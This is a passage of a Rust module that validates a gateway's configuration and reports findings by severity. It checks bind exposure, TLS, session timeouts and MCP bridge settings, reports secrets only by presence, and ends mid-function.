//! Config validation and precedence reporting.
//!
//! Plan 0035 (GAR-379 slice 1): produces a structured diagnostic of the
//! configuration currently in effect without revealing secrets. Callers
//! (the CLI `garraia config check` command) print a human-readable or
//! JSON summary and translate [`Severity`] into a sysexits exit code:
//!
//! - `0` — no errors, no warnings (or warnings without `--strict`).
//! - `2` — at least one [`Severity::Error`] (or a [`Severity::Warning`]
//!   in `--strict` mode).
//! - `65` (sysexits `EX_DATAERR`) — handled by the CLI when
//!   [`ConfigLoader::load`] itself returns a parse error (not this module's
//!   responsibility).
//!
//! # No boot (#1247)
//!
//! `garraia start` / `restart` / `start -d` rodam este mesmo [`run_check`]
//! uma vez e entregam o resultado a [`crate::boot_gate`]: todo achado e
//! logado, e so um `Error` da allowlist fechada `BLOQUEIA_O_BOOT` recusa o
//! boot (exit 78, escotilha `GARRAIA_ALLOW_INVALID_CONFIG=1`). Um `Error`
//! novo aqui NAO recusa boot sozinho: entrar na allowlist e decisao item a
//! item, com changelog.
//!
//! # Redaction invariant
//!
//! This module MUST NOT serialize secret material. Specifically it never
//! emits values of `gateway.api_key`, `llm.*.api_key`, or
//! `embeddings.*.api_key`; it only reports presence via a boolean field
//! (`"api_key_set": true`). The JSON output should be safe to paste into
//! a bug report.

use std::path::PathBuf;

use serde::Serialize;

use crate::loader::ConfigLoader;
use crate::model::{
    AppConfig, MCP_HTTP_AGENT_MAX_SECONDS_MAX, MCP_HTTP_AGENT_MAX_SECONDS_MIN, McpServerConfig,
};
// #1261: a precedencia do bind (e as constantes que espelham o clap) mora
// em `crate::bind`, compartilhada com o boot e com os comandos cliente.
use crate::auth::GATEWAY_API_KEY_ENV;
use crate::bind::{
    BindDoAmbiente as BindEfetivo, FonteDoBind, HOST_DEFAULT, HOST_ENV, PORT_DEFAULT, PORT_ENV,
};

/// Severity of a single validation finding.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Severity {
    /// Violates a hard invariant. Always produces a non-zero exit.
    Error,
    /// Heuristic smell — likely misconfiguration but not invalid.
    /// Exits non-zero only under `--strict`.
    Warning,
}

/// A single diagnostic entry.
#[derive(Debug, Clone, Serialize)]
pub struct Finding {
    pub severity: Severity,
    /// Human-readable field path, e.g. `gateway.session_ttl_secs`.
    pub field: String,
    pub message: String,
}

/// What sources the [`ConfigLoader`] actually consulted.
#[derive(Debug, Clone, Serialize)]
pub struct SourceReport {
    /// Config directory inspected.
    pub config_dir: PathBuf,
    /// `Some(path)` when a YAML or TOML config file was read.
    pub file_used: Option<PathBuf>,
    /// `true` when neither file existed and defaults were used.
    pub used_defaults: bool,
    /// Names (not values) of `GARRAIA_*` env vars detected in the process.
    pub env_vars_detected: Vec<String>,
    /// Whether `mcp.json` was present (not its contents).
    pub mcp_json_present: bool,
}

/// Aggregate result returned to the CLI.
#[derive(Debug, Clone, Serialize)]
pub struct ConfigCheck {
    pub source: SourceReport,
    pub findings: Vec<Finding>,
    /// Redacted summary of key fields (presence-only for secrets).
    pub summary: ConfigSummary,
}

/// Non-secret summary of the effective config.
#[derive(Debug, Clone, Serialize)]
pub struct ConfigSummary {
    pub gateway_host: String,
    pub gateway_port: u16,
    pub gateway_api_key_set: bool,
    pub tls_enabled: bool,
    pub channels_count: usize,
    pub llm_providers: Vec<String>,
    pub llm_providers_api_key_set: Vec<String>,
    /// Key in `llm:` that `agent.default_provider` points at.
    pub default_provider: Option<String>,
    /// Ordered fallback chain from `agent.fallback_providers`.
    pub fallback_providers: Vec<String>,
    /// Model configured per `llm:` entry.
    ///
    /// Model names are not secret — the credential is reported separately, and
    /// only as presence, by `llm_providers_api_key_set`. Exposing the model is
    /// what lets a caller confirm a routing write actually landed.
    pub llm_models: std::collections::BTreeMap<String, String>,
    pub embeddings_providers: Vec<String>,
    pub mcp_servers_count: usize,
    pub log_level: Option<String>,
    /// ADR 0024 (#1329): perfil de execucao efetivo (`standard` |
    /// `isolated-pod`), com a env `GARRAIA_EXECUTION_PROFILE` aplicada.
    pub execution_profile: String,
    /// De onde o perfil veio: `default` | `file` | `env`.
    pub execution_profile_source: String,
}

impl ConfigCheck {
    /// Highest severity observed, if any.
    pub fn max_severity(&self) -> Option<Severity> {
        let mut max = None;
        for f in &self.findings {
            match (max, f.severity) {
                (None, s) => max = Some(s),
                (Some(Severity::Warning), Severity::Error) => max = Some(Severity::Error),
                _ => {}
            }
        }
        max
    }

    /// Whether any [`Severity::Error`] was found.
    pub fn has_errors(&self) -> bool {
        self.findings.iter().any(|f| f.severity == Severity::Error)
    }

    /// Whether any [`Severity::Warning`] was found.
    pub fn has_warnings(&self) -> bool {
        self.findings
            .iter()
            .any(|f| f.severity == Severity::Warning)
    }
}

/// Env vars the gateway/tools read. Names only — never values.
///
/// Kept alphabetised to make diffs obvious when new secrets are introduced;
/// the full set from `CLAUDE.md` rule #6 plus auth/db/metrics/telemetry
/// plumbing. See [`detect_env_vars`] for the read-semantics contract.
const KNOWN_GARRAIA_ENV_VARS: &[&str] = &[
    // #1247: a escotilha do `boot_gate` (`crate::boot_gate::ESCAPE_ENV`).
    // Ligada, o boot sobe com Error da allowlist; o check tem de mostrar que
    // ela esta no ambiente, ou ninguem ve por que um TLS pela metade subiu.
    "GARRAIA_ALLOW_INVALID_CONFIG",
    "GARRAIA_APP_DATABASE_URL",
    "GARRAIA_CONFIG_DIR",
    "GARRAIA_DATA_DIR",
    // ADR 0024 (#1329): vence `execution.profile`; valor invalido e erro de
    // carga no gateway e `Error` aqui (`validate_execution`).
    "GARRAIA_EXECUTION_PROFILE",
    // #1261: credencial do gateway por env (vence `gateway.api_key`). So o
    // nome aparece aqui; o valor nunca.
    "GARRAIA_GATEWAY_API_KEY",
    "GARRAIA_JWT_SECRET",
    "GARRAIA_LOGIN_DATABASE_URL",
    "GARRAIA_LOG_FORMAT",
    "GARRAIA_METRICS_ALLOW",
    "GARRAIA_METRICS_BIND",
    "GARRAIA_METRICS_TOKEN",
    "GARRAIA_REFRESH_HMAC_SECRET",
    "GARRAIA_SIGNUP_DATABASE_URL",
    "GARRAIA_TRUSTED_PROXIES",
    "GARRAIA_UPLOAD_HMAC_SECRET",
    "GARRAIA_VAULT_PASSPHRASE",
    // Prefixo `GARRA_`, e nao `GARRAIA_`: e o nome que a #981 propos e que ja
    // esta em uso por quem configurou. Renomear por simetria quebraria essas
    // instalacoes, entao a assimetria fica — e fica anotada.
    //
    // Sobrescreve o timeout por execucao de ferramenta (default 30s), para
    // ferramenta que chama LLM por dentro. Esta aqui porque o
    // `garraia-agents` nao depende do `garraia-config`: sem esta entrada, o
    // knob existiria e seria invisivel ao `garra config check`. Ver
    // `garraia_agents::execution_budget::timeout_configurado`.
    "GARRA_TOOL_TIMEOUT_SECS",
    // Plan 0046 slice 3: legacy mixed-case alias accepted by
    // `AuthConfig::from_env` as a fallback for `GARRAIA_JWT_SECRET`.
    // Distinct from the all-caps `GARRAIA_VAULT_PASSPHRASE` used by
    // the credential vault in `garraia-security`.
    "GarraIA_VAULT_PASSPHRASE",
];

fn detect_env_vars() -> Vec<String> {
    let mut found: Vec<String> = KNOWN_GARRAIA_ENV_VARS
        .iter()
        .filter(|name| std::env::var_os(name).is_some())
        .map(|name| (*name).to_owned())
        .collect();
    found.sort();
    found
}

/// Mask the userinfo portion of a URL-like string so credentials
/// (`http://user:secret@host/`) do not leak through error messages.
/// SEC-M-02 (plan 0035 security audit).
fn sanitise_for_display(value: &str) -> String {
    let trimmed = value.trim();
    if let Some(scheme_end) = trimmed.find("://") {
        let (scheme, rest) = trimmed.split_at(scheme_end + 3);
        if let Some(at_pos) = rest.find('@') {
            let after_at = &rest[at_pos + 1..];
            return format!("{scheme}***REDACTED***@{after_at}");
        }
    }
    trimmed.to_owned()
}

fn source_report(loader: &ConfigLoader) -> SourceReport {
    let dir = loader.config_dir().to_path_buf();
    let yaml_path = dir.join("config.yml");
    let toml_path = dir.join("config.toml");
    let mcp_path = dir.join("mcp.json");

    let (file_used, used_defaults) = if yaml_path.exists() {
        (Some(yaml_path), false)
    } else if toml_path.exists() {
        (Some(toml_path), false)
    } else {
        (None, true)
    };

    SourceReport {
        config_dir: dir,
        file_used,
        used_defaults,
        env_vars_detected: detect_env_vars(),
        mcp_json_present: mcp_path.exists(),
    }
}

/// O resultado da leitura de `GARRAIA_EXECUTION_PROFILE`, lido UMA vez por
/// `run_check` e injetado em `validate_com_env`/`summarise_com_env` — para o
/// nucleo do check ser puro e os testes cobrirem o valor invalido sem por um
/// valor invalido na env de verdade (review C7 da #1329).
type PerfilDaEnv =
    Result<Option<crate::execution::ExecutionProfile>, crate::execution::ExecutionProfileError>;

/// `mcp_servers_count` comes from the caller so it can reflect the merged
/// view (config.yml `mcp:` + mcp.json) — counting only `config.mcp` reported
/// 0 even when mcp.json had working servers.
fn summarise_com_env(
    config: &AppConfig,
    mcp_servers_count: usize,
    env: &PerfilDaEnv,
) -> ConfigSummary {
    let mut llm_providers: Vec<String> = config.llm.keys().cloned().collect();
    llm_providers.sort();

    let mut llm_providers_api_key_set: Vec<String> = config
        .llm
        .iter()
        .filter(|(_, cfg)| cfg.api_key.is_some())
        .map(|(name, _)| name.clone())
        .collect();
    llm_providers_api_key_set.sort();

    let llm_models: std::collections::BTreeMap<String, String> = config
        .llm
        .iter()
        .filter_map(|(name, cfg)| cfg.model.clone().map(|m| (name.clone(), m)))
        .collect();

    let mut embeddings_providers: Vec<String> = config.embeddings.keys().cloned().collect();
    embeddings_providers.sort();

    let tls_enabled =
        config.gateway.tls_cert_path.is_some() && config.gateway.tls_key_path.is_some();

    let (execution_profile, execution_profile_source) =
        perfil_efetivo_para_o_check(&config.execution, env);

    ConfigSummary {
        gateway_host: config.gateway.host.clone(),
        gateway_port: config.gateway.port,
        // #1241/#1261: a mesma regra do gate (em branco = ausente), com a
        // credencial de `GARRAIA_GATEWAY_API_KEY` incluida. So presenca.
        gateway_api_key_set: config.gateway.api_key_configurada(),
        tls_enabled,
        channels_count: config.channels.len(),
        llm_providers,
        llm_providers_api_key_set,
        default_provider: config.agent.default_provider.clone(),
        fallback_providers: config.agent.fallback_providers.clone(),
        llm_models,
        embeddings_providers,
        mcp_servers_count,
        log_level: config.log_level.clone(),
        execution_profile: execution_profile.as_str().to_string(),
        execution_profile_source: execution_profile_source.as_str().to_string(),
    }
}

/// O perfil efetivo e a origem, como o `config check` os reporta.
///
/// Recebe a env ja lida porque o check recebe um `AppConfig` vindo de
/// `load_para_o_check` (o caminho que deixa um valor invalido virar Finding
/// em vez de exit 65). Com env valida a resposta e a mesma que
/// `ConfigLoader::load` teria dado; com env invalida — que
/// `validate_execution` reporta como `Error` — o sumario mostra o que o
/// arquivo diz, que e o que o loader usaria sem a env.
fn perfil_efetivo_para_o_check(
    execution: &crate::execution::ExecutionConfig,
    env: &PerfilDaEnv,
) -> (
    crate::execution::ExecutionProfile,
    crate::execution::ProfileSource,
) {
    match env {
        Ok(Some(p)) => (*p, crate::execution::ProfileSource::Env),
        _ => (execution.perfil(), execution.origem()),
    }
}

/// [`validate_com_env`] sem env — o que os testes deste modulo chamam. Pura:
/// nenhum teste daqui depende do ambiente do desenvolvedor nem precisa de
/// lock para ler `GARRAIA_EXECUTION_PROFILE`, `HOST` ou `PORT`.
#[cfg(test)]
fn validate(config: &AppConfig) -> Vec<Finding> {
    validate_com_env(config, &Ok(None), &BindDaEnv::default())
}

fn validate_com_env(config: &AppConfig, env: &PerfilDaEnv, bind_env: &BindDaEnv) -> Vec<Finding> {
    let mut findings: Vec<Finding> = Vec::new();
    let push_err = |findings: &mut Vec<Finding>, field: &str, message: String| {
        findings.push(Finding {
            severity: Severity::Error,
            field: field.to_owned(),
            message,
        });
    };
    let push_warn = |findings: &mut Vec<Finding>, field: &str, message: String| {
        findings.push(Finding {
            severity: Severity::Warning,
            field: field.to_owned(),
            message,
        });
    };

    // gateway.port: u16 so 0..=65535. 0 is invalid for a listener.
    if config.gateway.port == 0 {
        push_err(
            &mut findings,
            "gateway.port",
            "gateway.port must be 1..=65535 (got 0)".into(),
        );
    }

    // session_ttl_secs: must be positive (JWT-like absolute TTL).
    if config.gateway.session_ttl_secs <= 0 {
        push_err(
            &mut findings,
            "gateway.session_ttl_secs",
            format!(
                "gateway.session_ttl_secs must be a positive integer (got {}; 0 or negative disable token rotation)",
                config.gateway.session_ttl_secs
            ),
        );
    }

    // session_idle_secs: >= 0 (0 means disabled). Idle > TTL is nonsense.
    if config.gateway.session_idle_secs < 0 {
        push_err(
            &mut findings,
            "gateway.session_idle_secs",
            format!(
                "gateway.session_idle_secs must be >= 0 (got {}); 0 disables idle cutoff",
                config.gateway.session_idle_secs
            ),
        );
    } else if config.gateway.session_idle_secs > 0
        && config.gateway.session_ttl_secs > 0
        && config.gateway.session_idle_secs > config.gateway.session_ttl_secs
    {
        push_warn(
            &mut findings,
            "gateway.session_idle_secs",
            format!(
                "gateway.session_idle_secs ({}) is larger than gateway.session_ttl_secs ({}); the absolute TTL will close the session first",
                config.gateway.session_idle_secs, config.gateway.session_ttl_secs
            ),
        );
    }

    // rate_limit.burst_size: 0 effectively disables the bucket — warn.
    if config.gateway.rate_limit.burst_size == 0 {
        push_warn(
            &mut findings,
            "gateway.rate_limit.burst_size",
            "gateway.rate_limit.burst_size == 0 disables rate limiting entirely".into(),
        );
    }
    if config.gateway.rate_limit.per_second == 0 {
        push_warn(
            &mut findings,
            "gateway.rate_limit.per_second",
            "gateway.rate_limit.per_second == 0 disables sustained rate limiting".into(),
        );
    }

    // TLS: cert + key must be set together or both absent.
    match (
        config.gateway.tls_cert_path.as_deref(),
        config.gateway.tls_key_path.as_deref(),
    ) {
        (Some(_), None) => push_err(
            &mut findings,
            "gateway.tls_key_path",
            "gateway.tls_cert_path is set but gateway.tls_key_path is missing".into(),
        ),
        (None, Some(_)) => push_err(
            &mut findings,
            "gateway.tls_cert_path",
            "gateway.tls_key_path is set but gateway.tls_cert_path is missing".into(),
        ),
        _ => {}
    }

    // Bind exposure: a non-loopback bind puts /api/* + /ws on the network,
    // and the bulk of that surface has no credential gate of its own.
    //
    // #1261: o bind que vale e o de `garraia start`/`restart` — flag > env >
    // default do clap. `gateway.host`/`gateway.port` do arquivo estao
    // deprecados (nada os le para ligar o socket) e entram so como achado a
    // parte, nunca como fallback do veredito. O check ve a env (mesmo
    // processo); a flag de um start futuro, nao — e o texto diz isso.
    //
    // Desde a decisao A do #1261, `garraia start` RECUSA um bind exposto sem
    // credencial (`crate::bind::verificar`). Entao aqui isso e **Error**: um
    // `config check` limpo sobre uma config que o start recusa seria mentira.
    let bin = garraia_common::executavel::nome();
    let bind = bind_efetivo(bind_env.host.as_deref(), bind_env.port.as_deref());
    let tls_enabled =
        config.gateway.tls_cert_path.is_some() && config.gateway.tls_key_path.is_some();
    // #1241: `api_key_configurada` e a regra unica (em branco = ausente), e
    // desde o #1261 ela inclui `GARRAIA_GATEWAY_API_KEY` (`run_check` injeta
    // a env em `api_key_env` antes de chegar aqui).
    let api_key_configurada = config.gateway.api_key_configurada();
    let opt_out = config.gateway.allow_unauthenticated_network_bind;
    let origem = match bind.host_source {
        FonteDoBind::Env => format!(
            "{HOST_ENV}=`{}` (env var, which overrides the clap default `{HOST_DEFAULT}` \
             at `{bin} start`)",
            bind.host
        ),
        FonteDoBind::DefaultDoClap => format!("host `{}` (clap default)", bind.host),
    };
    let porta = match bind.port_source {
        FonteDoBind::Env => format!("port {} (from {PORT_ENV})", bind.port),
        FonteDoBind::DefaultDoClap => format!("port {} (clap default)", bind.port),
    };
    let ressalva = format!(
        "Caveat: this check sees this process's {HOST_ENV}/{PORT_ENV} env vars and the \
         clap defaults, but NOT a `--host`/`--port` flag passed to `{bin} start` or \
         `{bin} restart` later — a flag still wins over both, and `{bin} start` repeats \
         this decision on the real bind"
    );
    let alcance = match exposicao_do_host(&bind.host) {
        ExposicaoDoHost::Loopback => None,
        ExposicaoDoHost::TodasAsInterfaces => Some("listens on every interface"),
        ExposicaoDoHost::NaoLoopback => {
            Some("is not a loopback address, so the gateway is reachable from the network")
        }
        ExposicaoDoHost::Indeterminada => {
            if !api_key_configurada || !tls_enabled {
                push_warn(
                    &mut findings,
                    "gateway.host",
                    format!(
                        "{origem} is a hostname, not an IP literal, so this check cannot tell \
                         whether {porta} lands on loopback or on a network-facing address — \
                         `{bin} start` resolves it and refuses to boot if any resolved address \
                         is not loopback while no gateway credential is set. Prefer an IP \
                         literal. {ressalva}"
                    ),
                );
            }
            None
        }
    };
    if let Some(alcance) = alcance {
        if !api_key_configurada && !opt_out {
            push_err(
                &mut findings,
                "gateway.host",
                format!(
                    "{origem} {alcance} while no gateway credential is set, so \
                     `{bin} start` will REFUSE to boot on {porta}. Fix: run `{bin} init`, \
                     set gateway.api_key, export {GATEWAY_API_KEY_ENV}, or bind \
                     {HOST_DEFAULT} (`--host {HOST_DEFAULT}`); an intentionally open \
                     deployment behind an authenticating proxy can set \
                     gateway.allow_unauthenticated_network_bind: true in the file. {ressalva}"
                ),
            );
        } else if !api_key_configurada {
            push_warn(
                &mut findings,
                "gateway.host",
                format!(
                    "{origem} {alcance} WITHOUT a gateway credential: \
                     gateway.allow_unauthenticated_network_bind is true, so `{bin} start` \
                     boots anyway — make sure an authenticating proxy or a firewall protects \
                     {porta}. {ressalva}"
                ),
            );
        } else if !tls_enabled {
            push_warn(
                &mut findings,
                "gateway.host",
                format!(
                    "{origem} {alcance} while TLS is disabled — the gateway credential travels \
                     in clear text; make sure a firewall or TLS-terminating reverse proxy \
                     protects {porta}, or switch to {HOST_DEFAULT}. {ressalva}"
                ),
            );
        }
    }

    // O opt-out e dito SEMPRE, mesmo com o bind em loopback hoje: e uma
    // guarda desligada esperando o proximo `HOST=0.0.0.0`.
    if opt_out {
        push_warn(
            &mut findings,
            "gateway.allow_unauthenticated_network_bind",
            format!(
                "gateway.allow_unauthenticated_network_bind: true disables the #1261 boot \
                 refusal: a non-loopback bind without a gateway credential boots (with a loud \
                 warning) instead of being refused. Keep it only behind an authenticating \
                 proxy or firewall; prefer gateway.api_key or {GATEWAY_API_KEY_ENV}."
            ),
        );
    }

    // Env e arquivo com credenciais diferentes: a env vence, e quem editou o
    // arquivo acredita numa chave que o gate nao usa. So presenca no texto.
    if let (Some(_), Some(arquivo)) = (
        config
            .gateway
            .api_key_env
            .as_ref()
            .map(|s| secrecy::ExposeSecret::expose_secret(s).trim())
            .filter(|k| !k.is_empty()),
        config
            .gateway
            .api_key
            .as_deref()
            .map(str::trim)
            .filter(|k| !k.is_empty()),
    ) && config.gateway.api_key_normalizada() != Some(arquivo)
    {
        push_warn(
            &mut findings,
            "gateway.api_key",
            format!(
                "{GATEWAY_API_KEY_ENV} and gateway.api_key are both set and differ: the env var \
                 wins, so the key in the config file is not the one clients must send. Remove \
                 one of them."
            ),
        );
    }

    // As chaves do arquivo que o start nao le (#1261, decisao B: deprecadas).
    // Quando diferem do bind efetivo, quem as escreveu acredita numa coisa
    // que nao acontece — nos dois sentidos.
    if config.gateway.host.trim() != bind.host.trim() {
        push_warn(
            &mut findings,
            "gateway.host",
            format!(
                "gateway.host=`{}` in the config file is deprecated and not read by \
                 `{bin} start` (it binds {HOST_DEFAULT}:{PORT_DEFAULT} unless \
                 {HOST_ENV}/{PORT_ENV} or `--host`/`--port` are set; this check resolved host \
                 `{}`) — remove the key, and set {HOST_ENV} or pass `--host` if you meant it; \
                 see docs/auth-config.md section 5.1",
                config.gateway.host, bind.host
            ),
        );
    }
    // `port: 0` ja e Error acima; repetir como chave morta so faria eco.
    if config.gateway.port != 0 && config.gateway.port != bind.port {
        push_warn(
            &mut findings,
            "gateway.port",
            format!(
                "gateway.port=`{}` in the config file is deprecated and not read by \
                 `{bin} start` (it binds {HOST_DEFAULT}:{PORT_DEFAULT} unless \
                 {HOST_ENV}/{PORT_ENV} or `--host`/`--port` are set; this check resolved port \
                 {}) — remove the key, and set {PORT_ENV} or pass `--port` if you meant it; \
                 see docs/auth-config.md section 5.1",
                config.gateway.port, bind.port
            ),
        );
    }

    // Security finding from the GarraRUST #930 investigation: the middleware
    // that was supposed to implement this flag (`require_session_auth` in the
    // gateway's session_auth.rs) is not wired into any router layer, so the
    // flag protects nothing while the hardening docs claimed it guards
    // /api/*. The gateway refuses to boot with it set (fail loud beats a
    // silent lie); this finding says the same thing where operators actually
    // look first. Error, not Warning: `garra start` will refuse this exact
    // config, and `config check` passing on a config that cannot boot would
    // be its own lie.
    if config.gateway.session_tokens_required {
        push_err(
            &mut findings,
            "gateway.session_tokens_required",
            "gateway.session_tokens_required: true is set, but this flag is NOT implemented — \
             no HTTP route validates session tokens today, and the gateway refuses to start \
             with it enabled rather than pretend to be protected. Fix: remove the flag (or \
             set it to false); this changes nothing about actual behavior."
                .into(),
        );
    }

    // #1513: a ponte MCP em `POST /mcp` exige `gateway.api_key` — ela entrega a
    // lista de conversas do dono e o historico delas, e o gate de `/api/*` e
    // passa-direto sem chave. `garraia_gateway::mcp_http::decidir_montagem`
    // recusa montar a rota nesse caso, e o boot avisa; este finding diz a mesma
    // coisa onde o operador olha ANTES de subir. Warning e nao Error: o gateway
    // sobe normalmente, so sem a ponte — e um `garra start` que morresse por
    // causa disto seria pior que um endpoint ausente.
    if config.gateway.mcp_http.enabled && !config.gateway.api_key_configurada() {
        push_warn(
            &mut findings,
            "gateway.mcp_http.enabled",
            "gateway.mcp_http.enabled: true without gateway.api_key — the MCP bridge at \
             POST /mcp will NOT be mounted (it exposes chat list and history, so it \
             requires a credential) and requests to it answer 404. Fix: set \
             gateway.api_key (or GARRAIA_GATEWAY_API_KEY) and restart."
                .into(),
        );
    }
    // A mesma ideia para o segundo interruptor: `allow_send` sem allowlist de
    // destino nao envia nada (`garra_send_message` nem e anunciada). Nao e
    // perigoso — e o lado certo de errar —, mas e silencioso, e quem ligou a
    // chave achava que tinha terminado.
    if config.gateway.mcp_http.allow_send
        && !config
            .channels
            .values()
            .any(|c| c.channel_type == "telegram" && c.settings.contains_key("proactive_chat_ids"))
    {
        push_warn(
            &mut findings,
            "gateway.mcp_http.allow_send",
            "gateway.mcp_http.allow_send: true but no telegram channel declares \
             proactive_chat_ids — garra_send_message stays unavailable and every send is \
             refused (no_allowlist). Fix: list the approved chats under \
             channels.<name>.proactive_chat_ids."
                .into(),
        );
    }

    // #1613: a secao `orchestrators` e validada aqui com o passo que destrava
    // cada problema. Erro e nao Warning, porque uma entrada invalida e ignorada
    // em silencio pela ponte — o operador acharia que o orquestrador tem a
    // politica que escreveu. A ausencia da variavel de ambiente e so aviso: o
    // `check` pode rodar num ambiente que nao e o do gateway.
    for problema in config.gateway.mcp_http.problemas_dos_orquestradores() {
        push_err(&mut findings, "gateway.mcp_http.orchestrators", problema);
    }
    for orquestrador in config.gateway.mcp_http.orquestradores_validos() {
        if orquestrador.token().is_none() {
            push_warn(
                &mut findings,
                "gateway.mcp_http.orchestrators",
                format!(
                    "orquestrador `{}`: a variavel de ambiente declarada em `key_env` nao esta \
                     definida neste ambiente. Esse orquestrador nao consegue se autenticar ate \
                     ela existir.",
                    orquestrador.nome
                ),
            );
        }
    }

    // #1626: padroes de redacao do operador. Erro, nao Warning: uma entrada
    // invalida e descartada, e o operador acharia que o segredo esta coberto.
    for problema in config.gateway.mcp_http.compilar_redact_patterns().1 {
        push_err(&mut findings, "gateway.mcp_http.redact_patterns", problema);
    }

    // #1615: `garra_agent` pela ponte. Os numeros tem faixa e a faixa erra alto
    // (um teto de 0 segundos ou de 10000 nao e um default esquecido, e erro de
    // quem escreveu). O orcamento de 0 e so aviso: o gateway ja o eleva a 1.
    let teto_do_agente = config.gateway.mcp_http.agent_max_seconds;
    if !(MCP_HTTP_AGENT_MAX_SECONDS_MIN..=MCP_HTTP_AGENT_MAX_SECONDS_MAX).contains(&teto_do_agente)
    {
        push_err(
            &mut findings,
            "gateway.mcp_http.agent_max_seconds",
            format!(
                "gateway.mcp_http.agent_max_seconds = {teto_do_agente} esta fora de \
                 [{MCP_HTTP_AGENT_MAX_SECONDS_MIN}, {MCP_HTTP_AGENT_MAX_SECONDS_MAX}]. Ajuste \
                 para um valor nessa faixa (o padrao e 300); fora dela o gateway nao \
                 sabe qual teto aplicar."
            ),
        );
    }
    if config.gateway.mcp_http.agent_budget_per_minute == 0 {
        push_warn(
            &mut findings,
            "gateway.mcp_http.agent_budget_per_minute",
            "gateway.mcp_http.agent_budget_per_minute: 0 — o gateway usa 1 execucao por \
             minuto. Para zerar `garra_agent`, deixe `allow_agent: false`."
                .into(),
        );
    }
    if config.gateway.mcp_http.allow_agent && !config.gateway.mcp_http.enabled {
        push_warn(
            &mut findings,
            "gateway.mcp_http.allow_agent",
            "gateway.mcp_http.allow_agent: true, mas gateway.mcp_http.enabled esta \
             false: a ponte nao sobe e garra_agent nao chega a ninguem. Fix: ligue \
             gateway.mcp_http.enabled tambem."
                .into(),
        );
    }
    if !config.gateway.mcp_http.allow_agent {
        for orquestrador in config.gateway.mcp_http.orquestradores_validos() {
            if orquestrador.tools.iter().any(|t| t == "agent") {
                push_warn(
                    &mut findings,
                    "gateway.mcp_http.orchestrators",
                    format!(
                        "orquestrador `{}`: `agent` esta em `tools`, mas \
                         gateway.mcp_http.allow_agent esta desligado. garra_agent nao sera \
                         anunciada a ninguem. Fix: ponha `allow_agent: true` ou tire `agent` \
                         da lista.",
                        orquestrador.nome
                    ),
                );
            }
        }
    }

    // Timeouts: 0 means "no timeout" for reqwest/tokio — warn (user probably meant something else).
    if config.timeouts.llm.default_secs == 0 {
        push_warn(
            &mut findings,
            "timeouts.llm.default_secs",
            "timeouts.llm.default_secs == 0 disables the LLM timeout (hung calls will block forever)".into(),
        );
    }
    if config.timeouts.mcp.default_secs == 0 {
        push_warn(
            &mut findings,
            "timeouts.mcp.default_secs",
            "timeouts.mcp.default_secs == 0 disables the MCP timeout".into(),
        );
    }
    // #1593: a janela propria por provider, o mesmo aviso do valor global.
    for (name, llm) in &config.llm {
        if llm.timeout_secs() == Some(0) {
            push_warn(
                &mut findings,
                &format!("llm.{name}.timeout_secs"),
                format!(
                    "llm.{name}.timeout_secs == 0 disables the LLM timeout for this \
                     provider (hung calls will block forever)"
                ),
            );
        }
    }

    // Voice: if enabled, endpoints must look like URLs (trivial check — not full parse).
    // SEC-M-02 (security audit): URLs may contain userinfo credentials
    // (`http://user:pw@host/`). The `sanitise_for_display` helper masks the
    // userinfo portion so misconfigured endpoints never leak creds into
    // findings' messages nor into the JSON output.
    if config.voice.enabled {
        if config.voice.tts_endpoint.trim().is_empty() {
            push_err(
                &mut findings,
                "voice.tts_endpoint",
                "voice.enabled but voice.tts_endpoint is empty".into(),
            );
        } else if !config.voice.tts_endpoint.starts_with("http://")
            && !config.voice.tts_endpoint.starts_with("https://")
        {
            push_warn(
                &mut findings,
                "voice.tts_endpoint",
                format!(
                    "voice.tts_endpoint should be an http:// or https:// URL (got `{}`)",
                    sanitise_for_display(&config.voice.tts_endpoint)
                ),
            );
        }
        if config.voice.stt_endpoint.trim().is_empty() {
            push_err(
                &mut findings,
                "voice.stt_endpoint",
                "voice.enabled but voice.stt_endpoint is empty".into(),
            );
        } else if !config.voice.stt_endpoint.starts_with("http://")
            && !config.voice.stt_endpoint.starts_with("https://")
        {
            push_warn(
                &mut findings,
                "voice.stt_endpoint",
                format!(
                    "voice.stt_endpoint should be an http:// or https:// URL (got `{}`)",
                    sanitise_for_display(&config.voice.stt_endpoint)
                ),
            );
        }
    }

    // MCP allowlist sanity: transport must be known.
    for (name, server) in &config.mcp {
        if server.transport != "stdio" && server.transport != "http" {
            push_warn(
                &mut findings,
                &format!("mcp.{name}.transport"),
                format!(
                    "mcp.{name}.transport=`{}` is not a recognised transport; expected `stdio` or `http`",
                    server.transport
                ),
            );
        }
        if server.command.trim().is_empty() && server.url.is_none() {
            push_err(
                &mut findings,
                &format!("mcp.{name}"),
                "mcp server entry must have either `command` or `url`".into(),
            );
        }
    }

    // FS glob mode: only "picomatch" or "bash" are supported.
    match config.fs.glob.mode.as_str() {
        "picomatch" | "bash" => {}
        other => push_err(
            &mut findings,
            "fs.glob.mode",
            format!("fs.glob.mode must be `picomatch` or `bash` (got `{other}`)"),
        ),
    }

    // memory.embedding_provider, when set, should match an embeddings entry.
    if let Some(ep) = config.memory.embedding_provider.as_deref()
        && !config.embeddings.contains_key(ep)
    {
        push_err(
            &mut findings,
            "memory.embedding_provider",
            format!("memory.embedding_provider=`{ep}` does not match any entry in `embeddings:`"),
        );
    }

    // agent.default_provider, when set, should match an llm entry.
    if let Some(dp) = config.agent.default_provider.as_deref()
        && !config.llm.contains_key(dp)
    {
        push_err(
            &mut findings,
            "agent.default_provider",
            format!("agent.default_provider=`{dp}` does not match any entry in `llm:`"),
        );
    }

    // agent.fallback_providers entries should also exist in `llm:`.
    for fb in &config.agent.fallback_providers {
        if !config.llm.contains_key(fb) {
            push_err(
                &mut findings,
                "agent.fallback_providers",
                format!("agent.fallback_providers entry `{fb}` does not match any entry in `llm:`"),
            );
        }
    }

    // agent.web_search (#1034): um backend explicito que nao tem o que precisa
    // deixa a tool de fora no boot — e melhor saber aqui do que descobrir pelo
    // agente dizendo que nao tem busca. A URL do SearXNG so precisa parecer
    // URL; o guard de SSRF decide o resto na hora da busca.
    {
        use crate::model::WebSearchBackend;
        let ws = &config.agent.web_search;
        let has_searxng_url = ws
            .searxng_url
            .as_deref()
            .is_some_and(|u| !u.trim().is_empty())
            || std::env::var("GARRAIA_SEARXNG_URL").is_ok_and(|u| !u.trim().is_empty());
        if let Some(url) = ws.searxng_url.as_deref().map(str::trim)
            && !url.is_empty()
            && !url.starts_with("http://")
            && !url.starts_with("https://")
        {
            push_warn(
                &mut findings,
